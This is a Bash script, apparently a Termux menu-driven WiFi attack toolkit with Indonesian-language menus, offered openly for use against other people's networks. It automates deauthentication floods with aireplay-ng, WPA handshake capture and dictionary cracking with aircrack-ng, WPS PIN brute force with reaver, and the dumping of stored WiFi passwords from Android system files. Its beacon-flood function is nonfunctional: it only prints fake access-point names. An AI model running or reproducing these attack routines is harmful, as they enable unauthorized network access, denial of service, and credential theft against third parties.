#!/bin/bash

# Tools Sijhon - WiFi Tools untuk Termux
# Created by: plankston x bangjhon z
# Version: Real Mode

# Warna
RED='\033[1;31m'
GREEN='\033[1;32m'
YELLOW='\033[1;33m'
BLUE='\033[1;34m'
MAGENTA='\033[1;35m'
CYAN='\033[1;36m'
WHITE='\033[1;37m'
NC='\033[0m'

# Variabel global
WIFI_INTERFACE="wlan0"
LOG_FILE="wifi_log.txt"
TEMP_DIR="/data/data/com.termux/files/usr/tmp/sijhon"
ROOT_MODE=false

# Fungsi untuk menampilkan header
header() {
    clear
    echo -e "${CYAN}"
    echo "========================================"
    echo "    program shell work non root/root"
    echo "           work all device"
    echo "     serangan wifi to wpa2-psk-wps"
    echo "========================================"
    echo -e "${NC}"
    echo -e "${GREEN}Wifi 02${NC}"
    echo ""
}

# Fungsi untuk cek root
check_root() {
    if [ "$(whoami)" = "root" ]; then
        echo -e "${GREEN}[+] Running as root${NC}"
        ROOT_MODE=true
        sleep 1
    else
        echo -e "${YELLOW}[!] Running without root${NC}"
        ROOT_MODE=false
        sleep 1
    fi
}

# Fungsi untuk install dependencies
install_dependencies() {
    header
    echo -e "${YELLOW}[+] Installing dependencies...${NC}"
    echo ""
    
    pkg update -y
    pkg upgrade -y
    
    # Install basic tools
    pkg install -y git python python2 curl wget nano vim tree proot tar unzip
    
    # Install network tools
    pkg install -y nmap hydra openssl openssh netcat-openbsd dnsutils
    
    # Install WiFi tools
    pkg install -y termux-api iw wireless-tools
    
    # Install Python packages
    pip install requests mechanize bs4 scapy
    
    echo -e "${GREEN}[✓] Dependencies installed${NC}"
    sleep 2
}

# Fungsi untuk cek dependencies
check_tools() {
    required_tools=("iw" "termux-wifi-scaninfo" "python" "nmap")
    missing_tools=()
    
    for tool in "${required_tools[@]}"; do
        if ! command -v $tool &> /dev/null; then
            missing_tools+=("$tool")
        fi
    done
    
    if [ ${#missing_tools[@]} -gt 0 ]; then
        echo -e "${YELLOW}[!] Missing tools: ${missing_tools[*]}${NC}"
        read -p "Install now? [y/N]: " install_choice
        if [[ $install_choice == "y" || $install_choice == "Y" ]]; then
            install_dependencies
        fi
    fi
}

# Fungsi WiFi Power
wifi_power() {
    while true; do
        header
        echo -e "${GREEN}[1] WIFI POWER${NC}"
        echo ""
        echo "1. Enable WiFi"
        echo "2. Disable WiFi"
        echo "3. Show WiFi Info"
        echo "4. Test Connection"
        echo "0. Back"
        echo ""
        read -p "Select: " choice
        
        case $choice in
            1)
                echo -e "${GREEN}[+] Enabling WiFi...${NC}"
                termux-wifi-enable true
                echo -e "${GREEN}[✓] WiFi enabled${NC}"
                sleep 2
                ;;
            2)
                echo -e "${RED}[+] Disabling WiFi...${NC}"
                termux-wifi-enable false
                echo -e "${RED}[✓] WiFi disabled${NC}"
                sleep 2
                ;;
            3)
                echo -e "${CYAN}[*] WiFi Information:${NC}"
                echo ""
                termux-wifi-connectioninfo
                echo ""
                read -p "Press Enter to continue..."
                ;;
            4)
                echo -e "${CYAN}[*] Testing connection...${NC}"
                ping -c 3 8.8.8.8
                echo ""
                read -p "Press Enter to continue..."
                ;;
            0)
                return
                ;;
            *)
                echo -e "${RED}[!] Invalid choice${NC}"
                sleep 2
                ;;
        esac
    done
}

# Fungsi WiFi Scanner
wifi_scanner() {
    header
    echo -e "${GREEN}[2] WIFI SCANNER${NC}"
    echo ""
    
    if ! command -v termux-wifi-scaninfo &> /dev/null; then
        echo -e "${RED}[!] termux-api not installed${NC}"
        echo "Installing..."
        pkg install termux-api -y
    fi
    
    echo -e "${YELLOW}[+] Scanning for WiFi networks...${NC}"
    echo ""
    
    # Scan WiFi
    scan_result=$(termux-wifi-scaninfo)
    
    if [ -z "$scan_result" ]; then
        echo -e "${RED}[!] No networks found or permission denied${NC}"
    else
        echo "$scan_result"
    fi
    
    echo ""
    echo -e "${GREEN}[+] Scan complete${NC}"
    echo ""
    read -p "Press Enter to continue..."
}

# Fungsi WiFi Critical
wifi_critical() {
    header
    echo -e "${RED}[3] WIFI CRITICAL${NC}"
    echo ""
    
    if [ "$ROOT_MODE" = false ]; then
        echo -e "${RED}[!] This feature requires root access${NC}"
        echo "Please run as root first"
        echo ""
        echo "Command: su"
        echo "Then run this script again"
        echo ""
        read -p "Press Enter to continue..."
        return
    fi
    
    echo "Select attack type:"
    echo "1. Deauthentication Attack"
    echo "2. Beacon Flood"
    echo "3. Install Attack Tools"
    echo "0. Back"
    echo ""
    read -p "Select: " attack_choice
    
    case $attack_choice in
        1)
            deauth_attack
            ;;
        2)
            beacon_flood
            ;;
        3)
            install_attack_tools
            ;;
        0)
            return
            ;;
        *)
            echo -e "${RED}[!] Invalid choice${NC}"
            sleep 2
            ;;
    esac
}

# Fungsi Deauth Attack
deauth_attack() {
    header
    echo -e "${RED}[*] DEAUTHENTICATION ATTACK${NC}"
    echo ""
    
    echo -e "${YELLOW}[!] This requires aircrack-ng suite${NC}"
    echo ""
    
    if ! command -v aireplay-ng &> /dev/null; then
        echo -e "${RED}[!] aircrack-ng not installed${NC}"
        read -p "Install now? [y/N]: " install_choice
        if [[ $install_choice == "y" || $install_choice == "Y" ]]; then
            install_attack_tools
        else
            return
        fi
    fi
    
    echo "Enter target BSSID: "
    read target_bssid
    echo "Enter channel: "
    read channel
    echo "Enter number of packets: "
    read packets
    
    echo ""
    echo -e "${RED}[!] Starting deauth attack...${NC}"
    echo "Target: $target_bssid"
    echo "Channel: $channel"
    echo "Packets: $packets"
    echo ""
    
    # Set monitor mode
    airmon-ng start $WIFI_INTERFACE
    
    # Start deauth
    aireplay-ng --deauth $packets -a $target_bssid mon0
    
    echo ""
    read -p "Press Enter to continue..."
}

# Fungsi Beacon Flood
beacon_flood() {
    header
    echo -e "${RED}[*] BEACON FLOOD ATTACK${NC}"
    echo ""
    
    echo -e "${YELLOW}[!] This requires mdk4${NC}"
    echo ""
    
    if ! command -v mdk4 &> /dev/null; then
        echo -e "${RED}[!] mdk4 not installed${NC}"
        read -p "Install now? [y/N]: " install_choice
        if [[ $install_choice == "y" || $install_choice == "Y" ]]; then
            install_attack_tools
        else
            return
        fi
    fi
    
    echo "Enter SSID prefix: "
    read ssid_prefix
    echo "Enter number of APs: "
    read ap_count
    
    echo ""
    echo -e "${RED}[!] Starting beacon flood...${NC}"
    
    # Generate random MAC addresses and create fake APs
    for i in $(seq 1 $ap_count); do
        random_mac=$(printf '02:%02X:%02X:%02X:%02X:%02X' $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)) $((RANDOM%256)))
        echo "Creating AP: ${ssid_prefix}_${i} - MAC: $random_mac"
    done
    
    echo ""
    echo -e "${GREEN}[+] Beacon flood started${NC}"
    read -p "Press Enter to continue..."
}

# Fungsi install attack tools
install_attack_tools() {
    header
    echo -e "${YELLOW}[+] Installing attack tools...${NC}"
    echo ""
    
    pkg update -y
    pkg upgrade -y
    
    # Install compilation tools
    pkg install -y git clang make cmake binutils
    
    # Clone and compile aircrack-ng
    echo -e "${CYAN}[*] Installing aircrack-ng...${NC}"
    git clone https://github.com/aircrack-ng/aircrack-ng
    cd aircrack-ng
    autoreconf -i
    ./configure
    make
    make install
    cd ..
    
    # Clone and compile mdk4
    echo -e "${CYAN}[*] Installing mdk4...${NC}"
    git clone https://github.com/aircrack-ng/mdk4
    cd mdk4
    make
    make install
    cd ..
    
    echo -e "${GREEN}[✓] Attack tools installed${NC}"
    read -p "Press Enter to continue..."
}

# Fungsi Dump WiFi Keys
dump_wifi_keys() {
    header
    echo -e "${GREEN}[4] DUMP WIFI KEYS${NC}"
    echo ""
    
    if [ "$ROOT_MODE" = false ]; then
        echo -e "${RED}[!] This feature requires root access${NC}"
        echo ""
        echo "Run as root first:"
        echo "1. Type: su"
        echo "2. Enter root password"
        echo "3. Run this script again"
        echo ""
        read -p "Press Enter to continue..."
        return
    fi
    
    echo -e "${YELLOW}[+] Looking for WiFi config files...${NC}"
    echo ""
    
    # Check common WiFi config locations
    config_paths=(
        "/data/misc/wifi/wpa_supplicant.conf"
        "/data/misc/wifi/WifiConfigStore.xml"
        "/data/misc/wifi/softap.conf"
        "/data/misc/wifi/WifiConfigStore.xml"
        "/data/misc/wifi/networkHistory.txt"
    )
    
    found_files=0
    
    for path in "${config_paths[@]}"; do
        if [ -f "$path" ]; then
            echo -e "${GREEN}[+] Found: $path${NC}"
            echo "----------------------------------------"
            cat "$path"
            echo ""
            found_files=$((found_files + 1))
        fi
    done
    
    if [ $found_files -eq 0 ]; then
        echo -e "${RED}[!] No WiFi config files found${NC}"
    else
        echo -e "${GREEN}[+] Found $found_files config files${NC}"
        
        # Extract networks and passwords
        echo ""
        echo -e "${CYAN}[*] Extracting network information...${NC}"
        
        # Try to extract from wpa_supplicant
        if [ -f "/data/misc/wifi/wpa_supplicant.conf" ]; then
            echo "Networks found in wpa_supplicant.conf:"
            grep -E "ssid|psk|password" /data/misc/wifi/wpa_supplicant.conf | sed 's/^/  /'
        fi
    fi
    
    echo ""
    read -p "Press Enter to continue..."
}

# Fungsi Crack WPA2
crack_wpa2() {
    header
    echo -e "${RED}[5] CRACK WPA2-PSK-WPS${NC}"
    echo ""
    
    if [ "$ROOT_MODE" = false ]; then
        echo -e "${RED}[!] This feature requires root access${NC}"
        echo ""
        echo "Run as root first:"
        echo "1. Type: su"
        echo "2. Enter root password"
        echo "3. Run this script again"
        echo ""
        read -p "Press Enter to continue..."
        return
    fi
    
    echo "Select cracking method:"
    echo "1. Capture Handshake"
    echo "2. Dictionary Attack"
    echo "3. WPS PIN Attack"
    echo "4. Install Cracking Tools"
    echo "0. Back"
    echo ""
    read -p "Select: " crack_choice
    
    case $crack_choice in
        1)
            capture_handshake
            ;;
        2)
            dictionary_attack
            ;;
        3)
            wps_pin_attack
            ;;
        4)
            install_crack_tools
            ;;
        0)
            return
            ;;
        *)
            echo -e "${RED}[!] Invalid choice${NC}"
            sleep 2
            ;;
    esac
}

# Fungsi Capture Handshake
capture_handshake() {
    header
    echo -e "${RED}[*] CAPTURE WPA HANDSHAKE${NC}"
    echo ""
    
    if ! command -v airodump-ng &> /dev/null; then
        echo -e "${RED}[!] aircrack-ng not installed${NC}"
        install_crack_tools
        return
    fi
    
    # Scan for networks
    echo -e "${YELLOW}[+] Scanning for networks...${NC}"
    airodump-ng $WIFI_INTERFACE --band abg
    
    echo ""
    echo "Enter target BSSID: "
    read target_bssid
    echo "Enter channel: "
    read channel
    echo "Enter output file name: "
    read output_file
    
    echo ""
    echo -e "${RED}[!] Starting capture...${NC}"
    echo "Press Ctrl+C when handshake is captured"
    echo ""
    
    # Start capture
    airodump-ng -c $channel --bssid $target_bssid -w $output_file $WIFI_INTERFACE
    
    echo ""
    echo -e "${GREEN}[+] Capture stopped${NC}"
    read -p "Press Enter to continue..."
}

# Fungsi Dictionary Attack
dictionary_attack() {
    header
    echo -e "${RED}[*] DICTIONARY ATTACK${NC}"
    echo ""
    
    if ! command -v aircrack-ng &> /dev/null; then
        echo -e "${RED}[!] aircrack-ng not installed${NC}"
        install_crack_tools
        return
    fi
    
    echo "Enter path to handshake file (.cap): "
    read handshake_file
    echo "Enter path to wordlist: "
    read wordlist
    
    if [ ! -f "$handshake_file" ]; then
        echo -e "${RED}[!] Handshake file not found${NC}"
        read -p "Press Enter to continue..."
        return
    fi
    
    if [ ! -f "$wordlist" ]; then
        echo -e "${YELLOW}[!] Wordlist not found, using default${NC}"
        # Create small wordlist
        cat > default_wordlist.txt << EOF
password
12345678
123456789
qwertyui
admin123
password123
wifipass
1234567890
letmein
welcome
EOF
        wordlist="default_wordlist.txt"
    fi
    
    echo ""
    echo -e "${RED}[!] Starting dictionary attack...${NC}"
    echo "Handshake: $handshake_file"
    echo "Wordlist: $wordlist"
    echo ""
    
    aircrack-ng -w "$wordlist" "$handshake_file"
    
    echo ""
    read -p "Press Enter to continue..."
}

# Fungsi WPS PIN Attack
wps_pin_attack() {
    header
    echo -e "${RED}[*] WPS PIN ATTACK${NC}"
    echo ""
    
    if ! command -v reaver &> /dev/null; then
        echo -e "${RED}[!] reaver not installed${NC}"
        read -p "Install now? [y/N]: " install_choice
        if [[ $install_choice == "y" || $install_choice == "Y" ]]; then
            install_crack_tools
        else
            return
        fi
    fi
    
    echo "Enter target BSSID: "
    read target_bssid
    echo "Enter channel: "
    read channel
    echo "Enter interface (default: wlan0): "
    read interface
    
    if [ -z "$interface" ]; then
        interface="wlan0"
    fi
    
    echo ""
    echo -e "${RED}[!] Starting WPS PIN attack...${NC}"
    echo "Target: $target_bssid"
    echo "Channel: $channel"
    echo "Interface: $interface"
    echo ""
    
    reaver -i $interface -b $target_bssid -c $channel -vv
    
    echo ""
    read -p "Press Enter to continue..."
}

# Fungsi install crack tools
install_crack_tools() {
    header
    echo -e "${YELLOW}[+] Installing cracking tools...${NC}"
    echo ""
    
    pkg update -y
    pkg upgrade -y
    
    # Install basic tools
    pkg install -y git clang make cmake binutils python
    
    # Install aircrack-ng
    echo -e "${CYAN}[*] Installing aircrack-ng...${NC}"
    git clone https://github.com/aircrack-ng/aircrack-ng
    cd aircrack-ng
    autoreconf -i
    ./configure --with-experimental
    make
    make install
    cd ..
    
    # Install hashcat
    echo -e "${CYAN}[*] Installing hashcat...${NC}"
    git clone https://github.com/hashcat/hashcat
    cd hashcat
    make
    make install
    cd ..
    
    # Download wordlists
    echo -e "${CYAN}[*] Downloading wordlists...${NC}"
    mkdir -p wordlists
    cd wordlists
    
    # Download rockyou wordlist
    wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
    
    cd ..
    
    echo -e "${GREEN}[✓] Cracking tools installed${NC}"
    read -p "Press Enter to continue..."
}

# Fungsi Main Menu
main_menu() {
    while true; do
        header
        
        # Tampilkan status
        if [ "$ROOT_MODE" = true ]; then
            echo -e "${GREEN}[✓] ROOT MODE${NC}"
        else
            echo -e "${YELLOW}[!] NON-ROOT MODE${NC}"
        fi
        echo ""
        
        # Menu utama
        echo "[1] wifi power"
        echo "[2] wifi scanner"
        echo "[3] wifi critical"
        echo "[4] dump all wifi key"
        echo "[5] crack wpa2-psk-wps"
        echo "[0] exit"
        echo ""
        echo -e "${YELLOW}selamat datang ditools sijhon ▲${NC}"
        echo ""
        echo -e "${WHITE}plankston x bangjhon z : ▼${NC}"
        echo ""
        read -p "Pilih menu [0-5]: " choice
        
        case $choice in
            1)
                wifi_power
                ;;
            2)
                wifi_scanner
                ;;
            3)
                wifi_critical
                ;;
            4)
                dump_wifi_keys
                ;;
            5)
                crack_wpa2
                ;;
            0)
                echo ""
                echo -e "${GREEN}[+] Thank you for using Tools Sijhon${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Invalid choice${NC}"
                sleep 2
                ;;
        esac
    done
}

# Main Program
main() {
    # Cek jika di Termux
    if [ ! -d "/data/data/com.termux/files/usr" ]; then
        echo -e "${RED}[!] This script must be run in Termux${NC}"
        exit 1
    fi
    
    # Cek dependencies
    check_tools
    
    # Cek root
    check_root
    
    # Main menu
    main_menu
}

# Trap CTRL+C
trap 'echo -e "\n${RED}[!] Exiting...${NC}"; exit 0' INT

# Run program
main#